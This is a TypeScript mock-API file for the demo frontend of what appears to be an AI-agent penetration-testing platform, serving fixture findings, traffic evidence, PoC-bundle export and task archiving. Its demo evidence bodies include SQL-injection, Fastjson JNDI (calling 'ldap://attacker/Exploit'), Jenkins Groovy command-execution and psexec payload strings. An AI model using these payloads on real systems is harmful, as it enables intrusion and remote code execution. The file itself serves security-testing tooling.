// Mock routes: map (method, path) to the static data in lib/mock/data.
// Unmatched routes always return safe defaults ([] / {} / {ok:true}) so no page ever crashes.
// Only entered via the http() short-circuit in api.ts when NEXT_PUBLIC_MOCK=1.

import { ApiError } from "../api-fetch";
import {
  classifyCompanyScopeLine,
  companyScopeRuleError,
  isCompanyScopeKind,
  normalizeCompanyScopeValue,
} from "../company-scope";
import { isValidPoCParamName, pocDownloadFilename, summarizePoCBundle } from "../finding-poc";
import { normalizeScopePort, scopeKindSupportsPort, splitScopeValuePort } from "../scope-approval";
import { foldText } from "../task-list";
import type {
  Activity,
  AnsweredBlocker,
  ArchiveBatchItem,
  Asset,
  BatchControlItem,
  Company,
  CompanyScopeRule,
  Conversation,
  EvidenceBodyPreview,
  FindingRetest,
  FindingTraffic,
  FindingTrafficBinding,
  HuntScheduleBody,
  HuntWhen,
  IntentAsset,
  NotificationFilter,
  OwnProgram,
  PoCBundle,
  PoCBundleResponse,
  PoCParam,
  PoCStep,
  ScopeRow,
  StepEvalResult,
  Task,
  TaskArchive,
  TaskAssetMutation,
  TaskAssetScopeMutation,
  TaskCategory,
  TaskLLMResolution,
  TaskScopeRow,
  TaskTemplate,
  TrafficEvidenceRole,
  TrafficEvidenceSnapshot,
  VerifyReplayResponse,
  WorkingAgents,
} from "../types";
import * as D from "./data";

const delay = (ms = 120) => new Promise((r) => setTimeout(r, ms));

// Requests mutate a runtime copy, never the exported fixtures. This keeps module
// initialization deterministic for tests/HMR while preserving state across mock calls.
const mockInterceptHistory = structuredClone(D.interceptHistory);
const mockInterceptPending = structuredClone(D.interceptPending);
const mockInterceptDetails = structuredClone(D.interceptDetails);
const mockTasks = structuredClone(D.tasks);
let mockBrowserLinks = structuredClone(D.browserLinks);
let mockSignupsLimit = 5;
let mockBrowserLinkAt = Number.POSITIVE_INFINITY;

export function getMockTargetGatePosture(
  tasks: readonly (Pick<Task, "status" | "target_gate" | "turbo"> & { target_gate_opt_out?: boolean })[],
) {
  let ungated = 0;
  let explicitOptOut = 0;
  let turbo = 0;
  for (const task of tasks) {
    if (task.status === "done" || task.status === "failed" || task.status === "timeout") continue;
    if (typeof task.target_gate !== "boolean" || typeof task.target_gate_opt_out !== "boolean") {
      throw new Error("Unknown target gate state in mock task");
    }
    if (!task.target_gate) {
      ungated++;
      if (task.target_gate_opt_out) explicitOptOut++;
    }
    // Turbo is counted on its own: a Turbo task with the gate on is in neither count above.
    if (task.turbo === true) turbo++;
  }
  return {
    ungated_unfinished_tasks: ungated,
    explicit_opt_out_tasks: explicitOptOut,
    turbo_unfinished_tasks: turbo,
    observed_at: new Date().toISOString(),
  };
}
const mockFindings = structuredClone(D.findings);
const mockLLMRecords = structuredClone(D.llmRecords);
const mockProfileTimeouts = new Map(D.llmProfiles.map((p) => [Number(p.id), p.request_timeout_seconds ?? 0]));
const mockTaskTemplates = structuredClone(D.taskTemplates);
const mockTaskCategories = structuredClone(D.taskCategories);
const mockConversations = structuredClone(D.conversations);
const mockRetests: FindingRetest[] = [];
const mockRetestMessages: Record<number, Activity[]> = {};

// ── related traffic evidence (finding traffic) ─────────────────────────────────────────────
// The backend stores request/response snapshots in a separate evidence table; the frontend detail page renders them with FindingTrafficPanel.
// In the demo some findings have preset bindings whose snapshots reference mock captures (data.traffic.exchanges),
// and the rest return empty bindings. Without these routes the detail page would read an empty object and crash the whole page on bindings.length.
const mockExchangeById = new Map((D.traffic.exchanges ?? []).map((exchange) => [exchange.id, exchange]));

interface MockBindingSeed {
  traffic_id: string;
  role: TrafficEvidenceRole;
  note?: string;
}

// Preset traffic evidence per finding (finding id → bound captures). Requests are chosen to match the finding semantics,
// so the "Related traffic" section of the demo detail page looks realistic.
const mockFindingTrafficSeeds: Record<string, MockBindingSeed[]> = {
  "f-1": [
    { traffic_id: "x-2", role: "proof", note: "q parameter injection payload; the response echoes the MSSQL error." },
  ],
  "f-2": [
    { traffic_id: "x-8", role: "baseline", note: "Own order id=1001, as a normal baseline." },
    { traffic_id: "x-9", role: "proof", note: "Changing id=1002 reads another user's order without authorization." },
  ],
  "f-12": [
    { traffic_id: "x-15", role: "proof", note: "Fastjson @type JNDI payload that triggers a callback." },
    { traffic_id: "x-16", role: "verification", note: "A second request confirms command execution landed." },
  ],
  "f-15": [
    { traffic_id: "x-17", role: "baseline", note: "The Jenkins Script Console is reachable without authorization." },
    { traffic_id: "x-18", role: "proof", note: "scriptText executes a Groovy command and returns SYSTEM." },
  ],
  "f-17": [{ traffic_id: "x-19", role: "proof", note: "psexec logs into the domain controller DC01 as svc_deploy." }],
};

// The demo uses fixed message bodies to avoid blank Request/Response panes in the detail page.
const mockEvidenceBodies: Record<string, { req: string; resp: string }> = {
  "x-2": {
    req: "q=1' AND 1=CONVERT(int,@@version)--",
    resp: '{"error":"Conversion failed when converting the nvarchar value \'Microsoft SQL Server 2019 ...\' to data type int."}',
  },
  "x-8": { req: "", resp: '{"order_id":1001,"user_id":42,"amount":199.00}' },
  "x-9": {
    req: "",
    resp: '{"order_id":1002,"user_id":77,"amount":1299.00,"address":"Chaoyang, Beijing ****","phone":"138****6021"}',
  },
  "x-15": {
    req: '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/Exploit","autoCommit":true}',
    resp: '{"status":"error","message":"internal server error"}',
  },
  "x-16": { req: '{"cmd":"id"}', resp: '{"status":"ok","out":"uid=33(www-data) gid=33(www-data)"}' },
  "x-17": { req: "", resp: "<html><title>Jenkins Script Console</title>..." },
  "x-18": { req: "script=println 'whoami'.execute().text", resp: "nt authority\\system" },
  "x-19": { req: "[psexec] acme/svc_deploy@10.10.10.10", resp: "[*] Got SYSTEM on DC01" },
};

// Runtime state: finding id → binding list (add/remove/reorder, in-memory in the demo). Initialized from the seed on first access.
const mockFindingTraffic: Record<string, FindingTrafficBinding[]> = {};
const mockFindingTrafficVersion: Record<string, number> = {};
let mockBindingSeq = 900;

function mockBuildSnapshot(trafficId: string): TrafficEvidenceSnapshot {
  const exchange = mockExchangeById.get(trafficId);
  const capturedAt = exchange ? Math.floor(Date.parse(exchange.ts) / 1000) : 0;
  let pathAndQuery = "/";
  try {
    if (exchange) pathAndQuery = new URL(exchange.url).pathname + new URL(exchange.url).search;
  } catch {
    // Fall back to the root path.
  }
  const body = mockEvidenceBodies[trafficId];
  return {
    id: `snap-${trafficId}`,
    source_traffic_id: trafficId,
    captured_at: capturedAt,
    url: exchange?.url ?? "",
    method: exchange?.method ?? "GET",
    status: exchange?.status ?? 0,
    content_type: exchange?.content_type ?? "",
    req_head: `${exchange?.method ?? "GET"} ${pathAndQuery} HTTP/1.1\nHost: ${exchange?.host ?? ""}`,
    resp_head: `HTTP/1.1 ${exchange?.status ?? 0}\nContent-Type: ${exchange?.content_type ?? ""}`,
    req_hash: `req-${trafficId}`,
    resp_hash: `resp-${trafficId}`,
    req_len: body ? new TextEncoder().encode(body.req).length : 0,
    resp_len: exchange?.resp_len ?? (body ? new TextEncoder().encode(body.resp).length : 0),
  };
}

function mockTrafficBindings(findingID: string): FindingTrafficBinding[] {
  if (!mockFindingTraffic[findingID]) {
    const seeds = mockFindingTrafficSeeds[findingID] ?? [];
    mockFindingTraffic[findingID] = seeds.map((seed, index) => ({
      id: String(++mockBindingSeq),
      finding_id: findingID,
      snapshot_id: `snap-${seed.traffic_id}`,
      role: seed.role,
      note: seed.note ?? "",
      position: index,
      created_at: new Date(Date.now() - (seeds.length - index) * 1000).toISOString(),
      snapshot: mockBuildSnapshot(seed.traffic_id),
    }));
    mockFindingTrafficVersion[findingID] = 1;
  }
  return mockFindingTraffic[findingID];
}

function mockTrafficSummary(findingID: string): FindingTraffic {
  const bindings = mockTrafficBindings(findingID).map((binding, index) => ({
    ...binding,
    position: index,
    // List/summary endpoints strip the message heads, consistent with the backend trafficSummary.
    snapshot: { ...binding.snapshot, req_head: "", resp_head: "" },
  }));
  const version = mockFindingTrafficVersion[findingID] ?? 1;
  return { finding_id: findingID, version, report_version: version, bindings };
}

function mockTrafficCount(findingID: string): number {
  return mockTrafficBindings(findingID).length;
}

function mockEvidencePreview(text: string): EvidenceBodyPreview {
  return { content: text, offset: 0, total: text.length, next_offset: text.length, truncated: false, binary: false };
}

function mockNumericFindingID(findingID: string): number {
  const idx = D.findings.findIndex((item) => item.id === findingID);
  if (idx >= 0) return idx + 1;
  const parsed = Number.parseInt(findingID.replace(/\D/g, ""), 10);
  return Number.isFinite(parsed) && parsed > 0 ? parsed : 1;
}

const POC_PARAM_PLACEHOLDER_RE = /\$\{(ARTEX_POC_[A-Z0-9_]+)\}|\{\{(ARTEX_POC_[A-Z0-9_]+)\}\}/g;

function mockPyStringWithEnv(value: string): string {
  const parts: string[] = [];
  let cursor = 0;
  for (const match of value.matchAll(POC_PARAM_PLACEHOLDER_RE)) {
    const start = match.index ?? 0;
    if (start > cursor) parts.push(JSON.stringify(value.slice(cursor, start)));
    const paramName = match[1] ?? match[2];
    parts.push(`os.environ.get(${JSON.stringify(paramName)}, "")`);
    cursor = start + match[0].length;
  }
  if (cursor < value.length || parts.length === 0) {
    parts.push(JSON.stringify(value.slice(cursor)));
  }
  return parts.join(" + ");
}

function mockShellDoubleQuoteWithEnv(value: string): string {
  const escapeLiteral = (text: string) =>
    text.replaceAll("\\", "\\\\").replaceAll('"', '\\"').replaceAll("$", "\\$").replaceAll("`", "\\`");
  let out = '"';
  let cursor = 0;
  for (const match of value.matchAll(POC_PARAM_PLACEHOLDER_RE)) {
    const start = match.index ?? 0;
    if (start > cursor) out += escapeLiteral(value.slice(cursor, start));
    const paramName = match[1] ?? match[2];
    out += `\${${paramName}}`;
    cursor = start + match[0].length;
  }
  if (cursor < value.length) out += escapeLiteral(value.slice(cursor));
  return `${out}"`;
}

function mockShellSingleQuote(value: string): string {
  return `'${value.replaceAll("'", "'\\''")}'`;
}

function crc32Bytes(data: Uint8Array): number {
  let crc = 0xffffffff;
  for (const byte of data) {
    crc ^= byte;
    for (let bit = 0; bit < 8; bit++) {
      crc = (crc >>> 1) ^ (crc & 1 ? 0xedb88320 : 0);
    }
  }
  return (crc ^ 0xffffffff) >>> 0;
}

// Build a valid uncompressed (store, method 0) ZIP archive for demo downloads.
function mockBuildStoredZip(entries: Array<{ name: string; content: string }>): Uint8Array<ArrayBuffer> {
  const encoder = new TextEncoder();
  const prepared = entries.map((entry) => {
    const nameBytes = encoder.encode(entry.name);
    const dataBytes = encoder.encode(entry.content);
    return { nameBytes, dataBytes, crc: crc32Bytes(dataBytes), offset: 0 };
  });

  let localTotal = 0;
  let centralTotal = 0;
  for (const item of prepared) {
    item.offset = localTotal;
    localTotal += 30 + item.nameBytes.length + item.dataBytes.length;
    centralTotal += 46 + item.nameBytes.length;
  }

  const buffer = new ArrayBuffer(localTotal + centralTotal + 22);
  const bytes = new Uint8Array(buffer);
  const view = new DataView(buffer);
  let pos = 0;

  for (const item of prepared) {
    view.setUint32(pos, 0x04034b50, true);
    view.setUint16(pos + 4, 20, true);
    view.setUint16(pos + 6, 0x0800, true);
    view.setUint16(pos + 8, 0, true);
    view.setUint16(pos + 10, 0, true);
    view.setUint16(pos + 12, 0x0021, true);
    view.setUint32(pos + 14, item.crc, true);
    view.setUint32(pos + 18, item.dataBytes.length, true);
    view.setUint32(pos + 22, item.dataBytes.length, true);
    view.setUint16(pos + 26, item.nameBytes.length, true);
    view.setUint16(pos + 28, 0, true);
    bytes.set(item.nameBytes, pos + 30);
    bytes.set(item.dataBytes, pos + 30 + item.nameBytes.length);
    pos += 30 + item.nameBytes.length + item.dataBytes.length;
  }

  const centralOffset = pos;
  for (const item of prepared) {
    view.setUint32(pos, 0x02014b50, true);
    view.setUint16(pos + 4, 20, true);
    view.setUint16(pos + 6, 20, true);
    view.setUint16(pos + 8, 0x0800, true);
    view.setUint16(pos + 10, 0, true);
    view.setUint16(pos + 12, 0, true);
    view.setUint16(pos + 14, 0x0021, true);
    view.setUint32(pos + 16, item.crc, true);
    view.setUint32(pos + 20, item.dataBytes.length, true);
    view.setUint32(pos + 24, item.dataBytes.length, true);
    view.setUint16(pos + 28, item.nameBytes.length, true);
    view.setUint16(pos + 30, 0, true);
    view.setUint16(pos + 32, 0, true);
    view.setUint16(pos + 34, 0, true);
    view.setUint16(pos + 36, 0, true);
    view.setUint32(pos + 38, 0, true);
    view.setUint32(pos + 42, item.offset, true);
    bytes.set(item.nameBytes, pos + 46);
    pos += 46 + item.nameBytes.length;
  }

  view.setUint32(pos, 0x06054b50, true);
  view.setUint16(pos + 4, 0, true);
  view.setUint16(pos + 6, 0, true);
  view.setUint16(pos + 8, prepared.length, true);
  view.setUint16(pos + 10, prepared.length, true);
  view.setUint32(pos + 12, centralTotal, true);
  view.setUint32(pos + 16, centralOffset, true);
  view.setUint16(pos + 20, 0, true);
  return bytes;
}

function mockBuildPoCBundleResponse(finding: (typeof mockFindings)[number]): PoCBundleResponse {
  const bindings = mockTrafficBindings(finding.id);
  const numericFindingID = mockNumericFindingID(finding.id);
  const params: PoCParam[] = [];
  const steps: PoCStep[] = bindings.map((binding, index) => {
    const snap = binding.snapshot;
    const rawUrl = snap.url || "https://example.com/";
    let scheme = "https";
    let host = "example.com";
    let port: number | undefined;
    let path = "/";
    try {
      const parsed = new URL(rawUrl);
      scheme = parsed.protocol.replace(":", "") || "https";
      host = parsed.hostname || "example.com";
      port = parsed.port ? Number(parsed.port) : undefined;
      path = `${parsed.pathname}${parsed.search}` || "/";
    } catch {
      // Keep defaults for non-URL mock entries.
    }
    const method = (snap.method || "GET").toUpperCase();
    const mutating = !["GET", "HEAD", "OPTIONS"].includes(method);
    const body = mockEvidenceBodies[snap.source_traffic_id] ?? { req: "", resp: "" };
    const headers: PoCStep["headers"] = [{ name: "Host", value: port ? `${host}:${port}` : host }];
    if (body.req && snap.content_type) {
      headers.push({ name: "Content-Type", value: snap.content_type });
    }
    if (finding.vulnclass.toLowerCase().includes("idor")) {
      const paramName = "ARTEX_POC_AUTH_HEADER";
      headers.push({
        name: "Authorization",
        value: `Bearer \${${paramName}}`,
        parameterized: true,
        param_name: paramName,
      });
      if (!params.some((p) => p.name === paramName)) {
        params.push({
          name: paramName,
          kind: "header",
          header_name: "Authorization",
          scheme: "Bearer",
          required: true,
          description: "Bearer token or session header for an authenticated test account.",
          step_indices: [index],
        });
      }
    }
    const marker = body.resp.slice(0, Math.min(32, body.resp.length)).trim();
    return {
      index,
      binding_id: Number(binding.id) || index + 1,
      source_traffic_id: snap.source_traffic_id,
      role: binding.role,
      note: binding.note || undefined,
      method,
      scheme,
      host,
      port,
      path,
      raw_target: rawUrl,
      headers,
      body_text: body.req || undefined,
      content_type: snap.content_type || undefined,
      mutating,
      expected: {
        status_code: snap.status || 200,
        content_type_prefix: snap.content_type || undefined,
        body_contains: marker ? [marker] : undefined,
        min_response_bytes: snap.resp_len > 0 ? Math.max(1, Math.floor(snap.resp_len / 2)) : undefined,
      },
    };
  });

  const first = steps[0];
  const targetOrigin = first ? `${first.scheme}://${first.host}${first.port ? `:${first.port}` : ""}` : undefined;
  const completeness: PoCBundle["completeness"] = steps.length === 0 ? "narrative_only" : "executable";
  const warnings: string[] = [];
  if (steps.length === 0) {
    warnings.push("No HTTP traffic evidence is linked to this finding; export is narrative-only.");
  }
  if (steps.some((step) => step.mutating)) {
    warnings.push("Bundle contains mutating HTTP step(s); replay requires explicit opt-in.");
  }

  const bundle: PoCBundle = {
    schema: "artex.poc_bundle.v1",
    finding_id: numericFindingID,
    title: finding.name || finding.vulnclass,
    vuln_class: finding.vulnclass,
    severity: finding.severity,
    proof_basis: steps.length > 0 ? "linked_traffic" : "narrative",
    generated_at: new Date().toISOString(),
    completeness,
    target_origin: targetOrigin,
    warnings: warnings.length > 0 ? warnings : undefined,
    parameters: params.length > 0 ? params : undefined,
    steps,
  };

  const reproPy =
    steps.length > 0
      ? [
          "#!/usr/bin/env python3",
          `"""ARTEX PoC bundle for finding #${numericFindingID}: ${bundle.title}."""`,
          "import os, urllib.request",
          "",
          ...params.map((p) => `${p.name} = os.environ["${p.name}"]`),
          ...steps.map((s) => {
            const extraHeaders = (s.headers ?? []).filter((h) => h.name.toLowerCase() !== "host");
            const args = [JSON.stringify(s.raw_target)];
            if (s.body_text) args.push(`data=${JSON.stringify(s.body_text)}.encode("utf-8")`);
            if (extraHeaders.length > 0) {
              const entries = extraHeaders.map((h) => `${JSON.stringify(h.name)}: ${mockPyStringWithEnv(h.value)}`);
              args.push(`headers={${entries.join(", ")}}`);
            }
            args.push(`method=${JSON.stringify(s.method)}`);
            return `# Step ${s.index + 1} (${s.role}): ${s.method} ${s.raw_target}\nreq = urllib.request.Request(${args.join(", ")})\nwith urllib.request.urlopen(req, timeout=15) as resp:\n    assert resp.status == ${s.expected.status_code ?? 200}`;
          }),
          'print("PoC steps completed")',
        ].join("\n")
      : "";

  const reproSh =
    steps.length > 0
      ? [
          "#!/usr/bin/env bash",
          "set -euo pipefail",
          `# ARTEX PoC bundle for finding #${numericFindingID}: ${bundle.title}`,
          ...params.map((p) => `: "\${${p.name}:?Set ${p.name} before running}"`),
          ...steps.map((s) => {
            const parts = ["curl", "-fsS", "-X", s.method];
            for (const h of (s.headers ?? []).filter((item) => item.name.toLowerCase() !== "host")) {
              parts.push("-H", mockShellDoubleQuoteWithEnv(`${h.name}: ${h.value}`));
            }
            if (s.body_text) {
              parts.push("-d", mockShellSingleQuote(s.body_text));
            }
            parts.push(JSON.stringify(s.raw_target), ">/dev/null");
            return parts.join(" ");
          }),
        ].join("\n")
      : "";

  return { bundle, repro_py: reproPy, repro_sh: reproSh };
}

function advanceMockRetests() {
  for (const retest of mockRetests) {
    if (retest.status !== "running" || retest.conversation_id == null) continue;
    if (Date.now() - Date.parse(retest.created_at) < 15000) continue;
    retest.status = "completed";
    retest.verdict = "inconclusive";
    retest.summary =
      "The demo environment did not run real verification, so the finding's current status cannot be confirmed.";
    retest.evidence =
      "### Demo record\n\nLinked to the original finding. This environment has no real Agent connected and sent no requests to the target; run the retest in a real deployment.";
    retest.finished_at = new Date().toISOString();
    mockRetestMessages[retest.conversation_id].push({
      seq: 3,
      worker: "retester",
      ts: retest.finished_at,
      kind: "text",
      summary: retest.summary,
      detail: retest.evidence,
    });
  }
}

function stopMockRetest(conversationID: number) {
  for (const retest of mockRetests) {
    if (retest.conversation_id !== conversationID || !["pending", "running"].includes(retest.status)) continue;
    retest.status = "stopped";
    retest.finished_at = new Date().toISOString();
    retest.error = "Demo retest stopped";
  }
}
const mockIntents = structuredClone(D.intents);
const mockAnsweredBlockers = new Set<string>();
const mockAnsweredList: { task: string; item: AnsweredBlocker }[] = [];
const mockCompanies = structuredClone(D.companies);
const mockAssets = structuredClone(D.assets);
const mockActivity = structuredClone(D.activity);
type MockTaskArchiveSnapshot = {
  task: Task;
  numericTaskID: number;
  assetIDs: number[];
  assetSources: Array<[number, MockTaskAssetSource]>;
};
type MockTaskArchive = TaskArchive & { snapshot: MockTaskArchiveSnapshot };
const mockTaskArchives: MockTaskArchive[] = [];
let nextMockTaskArchiveID = 1;
const mockTaskAssetIDs = new Map(D.tasks.map((task, index) => [task.id, index + 1]));
const mockTaskScopes = new Map<string, TaskScopeRow[]>();
const mockDreamerSettings = new Map<string, { enabled: boolean; revision: string }>();
type MockTaskAssetSource = Pick<Asset, "task_source" | "task_source_summary" | "task_source_node_id">;
const mockTaskAssetSources = new Map<string, MockTaskAssetSource>();
let nextMockTaskAssetID = D.tasks.length + 1;
let mockActiveTask = D.ACTIVE_TASK;

// The files of each demo skill with their content. A folder is an entry of its own
// and ends in "/", as in the file list of the server.
const mockSkillFiles = new Map<string, Map<string, string>>();
for (const skill of D.skills) {
  const files = new Map<string, string>();
  for (const file of skill.files) {
    mockMakeSkillFolder(files, file.split("/").slice(0, -1));
    files.set(file, "# SKILL.md\n\n(demo) This is a sample description file for this skill.");
  }
  mockSkillFiles.set(skill.name, files);
}

// Makes a folder and the folders above it, unless a file has one of these names.
function mockMakeSkillFolder(files: Map<string, string>, segments: string[]): void {
  const folders = segments.map((_, i) => segments.slice(0, i + 1).join("/"));
  if (folders.some((folder) => files.has(folder))) throw new ApiError("a file exists where a folder is needed", 409);
  for (const folder of folders) files.set(`${folder}/`, "");
}

// A folder, then everything in it, then the next name, as the server walks them.
function mockSkillFileList(skill: string): string[] {
  const key = (path: string) => path.replaceAll("/", "\0");
  return [...(mockSkillFiles.get(skill)?.keys() ?? [])].sort((a, b) => (key(a) < key(b) ? -1 : 1));
}

// Splits a path by the rules of skillRelPath on the server, so that "./a" is "a". The
// server refuses some visible characters, and all that look like nothing or a space.
function mockSkillSegments(path: string): string[] {
  const invalid = (reason: string) => new ApiError(`invalid path${reason}`, 400);
  if (!path || new TextEncoder().encode(path).length > 512) throw invalid(": empty or too long");
  const illegal = [...path].find(
    (char) => /[\\%#?*:"<>|\ufffd\p{Cf}\p{Co}\p{Cs}]|(?! )\p{White_Space}/u.test(char) || char < " " || char === "\x7f",
  );
  if (illegal) throw invalid(`: illegal character ${mockQuoteChar(illegal)}`);
  if (path.includes("..")) throw invalid(": '..' not allowed");
  if (path.startsWith("/") || path.includes("//")) throw invalid(": must be relative with no empty segments");
  const segments = path.split("/").filter((segment) => segment && segment !== ".");
  if (segments.length === 0) throw invalid("");
  return segments;
}

// An invisible character is shown by its number, as in Go.
function mockQuoteChar(char: string): string {
  if (char === "\\") return "'\\\\'";
  if (/[!-~\ufffd]/.test(char)) return `'${char}'`;
  const code = char.codePointAt(0) ?? 0;
  if (code < 0x80) return `'\\x${code.toString(16).padStart(2, "0")}'`;
  if (code > 0xffff) return `'\\U${code.toString(16).padStart(8, "0")}'`;
  return `'\\u${code.toString(16).padStart(4, "0")}'`;
}

// /skills/{name}/files, /skills/{name}/files/{file...} and /skills/{name}/dirs
function mockSkillPath(m: string, seg: string[], b: Record<string, unknown>): unknown {
  const files = mockSkillFiles.get(seg[1]);
  if (!files) throw new ApiError("skill not found", 404);
  if (seg[2] === "dirs") {
    const folder = mockSkillSegments(String(b.path ?? ""));
    mockMakeSkillFolder(files, folder);
    return { dir: folder.join("/") };
  }
  if (seg.length === 3) return { files: mockSkillFileList(seg[1]) };
  const segments = mockSkillSegments(seg.slice(3).map(decodeURIComponent).join("/"));
  const file = segments.join("/");
  if (m === "PUT") {
    if (b.create && b.content) throw new ApiError("create makes an empty file, save the content afterwards", 400);
    if (files.has(`${file}/`) || (b.create && files.has(file))) throw new ApiError("file already exists", 409);
    mockMakeSkillFolder(files, segments.slice(0, -1));
    files.set(file, String(b.content ?? ""));
    return { ok: true };
  }
  if (m === "DELETE") {
    const deleted = [...files.keys()].filter((path) => path === file || path.startsWith(`${file}/`));
    if (deleted.length === 0) throw new ApiError("not found", 404);
    for (const path of deleted) files.delete(path);
    return { deleted: file };
  }
  const content = files.get(file);
  if (content === undefined) throw new ApiError("file not found", 404);
  return { content, file };
}

function mockTaskAssetSourceKey(taskID: string, assetID: number): string {
  return JSON.stringify([taskID, assetID]);
}

function publicMockTaskArchive(archive: MockTaskArchive): TaskArchive {
  const { snapshot: _snapshot, ...item } = archive;
  return structuredClone(item);
}

function mockArchiveTaskID(taskID: string): number {
  const numeric = Number(taskID);
  if (Number.isSafeInteger(numeric) && numeric > 0) return numeric;
  return mockTaskAssetID(taskID) ?? 0;
}

function mockTaskArchiveBlocker(taskID: string): string | undefined {
  return mockTasks.find(
    (candidate) =>
      candidate.id !== taskID &&
      (candidate.source_task_ids ?? []).map(String).includes(taskID) &&
      !mockTaskArchives.some(
        (archive) =>
          archive.snapshot.task.id === candidate.id &&
          (archive.state === "archive_queued" || archive.state === "archiving"),
      ),
  )?.id;
}

// mockWorkingAgents walks each agent of the running demo task through its steps, by the
// clock. The other running task alternates between a planning round and a pause.
function mockWorkingAgents(taskID: string | undefined): WorkingAgents {
  const task = mockTasks.find((item) => item.id === taskID);
  if (!task) throw new ApiError("task not found", 404);
  const status = task.paused ? "paused" : task.status;
  if (status !== "running") return { agents: [], status };
  const crew = D.workingCrew[task.id] ?? [];
  const now = Date.now();
  const agents = crew.flatMap(({ steps, seconds, ...agent }, index) => {
    const length = seconds * 1000;
    const turn = Math.floor((now + index * 2300) / length);
    const step = steps[turn % steps.length];
    if (!step) return []; // away
    const since = new Date(turn * length - index * 2300).toISOString();
    return [{ ...agent, thinking: step === "think", ...(step === "think" ? {} : step), since }];
  });
  return { agents, status };
}

function publicMockTask(task: Task): Task {
  const item = structuredClone(task);
  const blocker = mockTaskArchiveBlocker(task.id);
  if (blocker) item.archive_blocked_by_task_id = blocker;
  else delete item.archive_blocked_by_task_id;
  return item;
}

// GET /tasks?goal=excerpt: a long goal is an excerpt.
function listedMockTask(task: Task): Task {
  const item = publicMockTask(task);
  const goal = [...item.goal];
  if (goal.length <= 300) return item;
  // Any value that follows the full goal will do here; the server sends a hash too.
  let hash = 0;
  for (const char of item.goal) hash = (hash * 31 + (char.codePointAt(0) ?? 0)) % 0x1_0000_0000;
  return { ...item, goal: `${goal.slice(0, 300).join("")}…`, goal_truncated: true, goal_hash: hash.toString(16) };
}

function mockArchiveTask(taskID: string): MockTaskArchive {
  const task = mockTasks.find((item) => item.id === taskID);
  if (!task) throw new Error("task not found");
  if (!["paused", "done", "failed", "timeout"].includes(task.status) && !task.paused) {
    throw new Error(task.queued ? "A queued task must be paused first" : "A running task must be paused first");
  }
  const existing = mockTaskArchives.find((item) => item.task_id === mockArchiveTaskID(taskID));
  if (existing) throw new Error("task is already in the archive queue");
  const dependent = mockTasks.find(
    (candidate) =>
      candidate.id !== taskID &&
      (candidate.source_task_ids ?? []).map(String).includes(taskID) &&
      !mockTaskArchives.some(
        (archive) =>
          archive.snapshot.task.id === candidate.id &&
          (archive.state === "archive_queued" || archive.state === "archiving"),
      ),
  );
  if (dependent)
    throw new Error(`The task is directly inherited by unarchived task #${dependent.id} and cannot be archived yet`);

  const numericTaskID = mockArchiveTaskID(taskID);
  const assetIDs = mockAssets.filter((asset) => asset.task_ids.includes(numericTaskID)).map((asset) => asset.id);
  const assetSources: Array<[number, MockTaskAssetSource]> = [];
  for (const assetID of assetIDs) {
    const source = mockTaskAssetSources.get(mockTaskAssetSourceKey(taskID, assetID));
    if (source) assetSources.push([assetID, structuredClone(source)]);
  }
  const findings = mockFindings.filter((finding) => finding.task_id === taskID);
  const llmRecords = mockLLMRecords.filter((record) => record.task_id === taskID);
  const tokens = task.tokens ?? { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 };
  const now = new Date().toISOString();
  const archive: MockTaskArchive = {
    id: nextMockTaskArchiveID++,
    task_id: numericTaskID,
    state: "archive_queued",
    phase: "Waiting to archive",
    progress: 0,
    format_version: 1,
    original_size: 0,
    compressed_size: 0,
    task_name: task.name ?? "",
    task_description: task.description,
    task_goal: task.goal,
    original_status: task.status,
    category_id: task.category_id,
    category_name: task.category_name,
    source_task_ids: (task.source_task_ids ?? []).map(mockArchiveTaskID).filter((id) => id > 0),
    remaining_timeout_seconds: 0,
    data_counts: {
      assets: assetIDs.length,
      findings: findings.length,
      llm_records: llmRecords.length,
    },
    aggregate_stats: {
      tokens: {
        calls: llmRecords.length,
        input_tokens: tokens.input_tokens,
        output_tokens: tokens.output_tokens,
        cache_read_tokens: tokens.cache_read_tokens,
        cache_write_tokens: tokens.cache_write_tokens,
      },
      findings: findings.reduce<Record<string, number>>((counts, finding) => {
        counts[finding.severity] = (counts[finding.severity] ?? 0) + 1;
        return counts;
      }, {}),
    },
    requested_at: now,
    created_at: now,
    updated_at: now,
    snapshot: { task: structuredClone(task), numericTaskID, assetIDs, assetSources },
  };
  mockTaskArchives.unshift(archive);
  setTimeout(() => {
    if (archive.state !== "archive_queued") return;
    archive.state = "archiving";
    archive.phase = "Compressing task data";
    archive.progress = 55;
    archive.updated_at = new Date().toISOString();
  }, 100);
  setTimeout(() => {
    if (archive.state !== "archiving" && archive.state !== "archive_queued") return;
    archive.state = "ready";
    archive.phase = "Archive complete";
    archive.progress = 100;
    archive.archived_at = new Date().toISOString();
    archive.updated_at = archive.archived_at;
    archive.original_size = Math.max(4096, JSON.stringify(archive.snapshot).length * 4);
    archive.compressed_size = Math.max(1024, Math.round(archive.original_size * 0.32));
    const index = mockTasks.findIndex((item) => item.id === taskID);
    if (index >= 0) mockTasks.splice(index, 1);
    for (const asset of mockAssets) asset.task_ids = asset.task_ids.filter((id) => id !== numericTaskID);
    deleteMockTaskAssetSources(taskID);
    if (mockActiveTask === taskID) {
      mockActiveTask = mockTasks[0]?.id ?? "";
      for (const item of mockTasks) item.active = item.id === mockActiveTask;
    }
  }, 500);
  return archive;
}

function mockRestoreArchive(archive: MockTaskArchive): void {
  if (archive.state !== "ready" && archive.state !== "restore_failed")
    throw new Error("the archive's current state cannot be restored");
  archive.state = "restore_queued";
  archive.phase = "Waiting to restore";
  archive.progress = 0;
  archive.error = undefined;
  archive.updated_at = new Date().toISOString();
  setTimeout(() => {
    if (archive.state !== "restore_queued") return;
    archive.state = "restoring";
    archive.phase = "Restoring task data";
    archive.progress = 60;
    archive.updated_at = new Date().toISOString();
  }, 100);
  setTimeout(() => {
    if (archive.state !== "restoring" && archive.state !== "restore_queued") return;
    const restored = structuredClone(archive.snapshot.task);
    restored.active = false;
    restored.queued = false;
    if (!mockTasks.some((task) => task.id === restored.id)) mockTasks.push(restored);
    mockTaskAssetIDs.set(restored.id, archive.snapshot.numericTaskID);
    for (const assetID of archive.snapshot.assetIDs) {
      const asset = mockAssets.find((candidate) => candidate.id === assetID);
      if (asset && !asset.task_ids.includes(archive.snapshot.numericTaskID)) {
        asset.task_ids.push(archive.snapshot.numericTaskID);
      }
    }
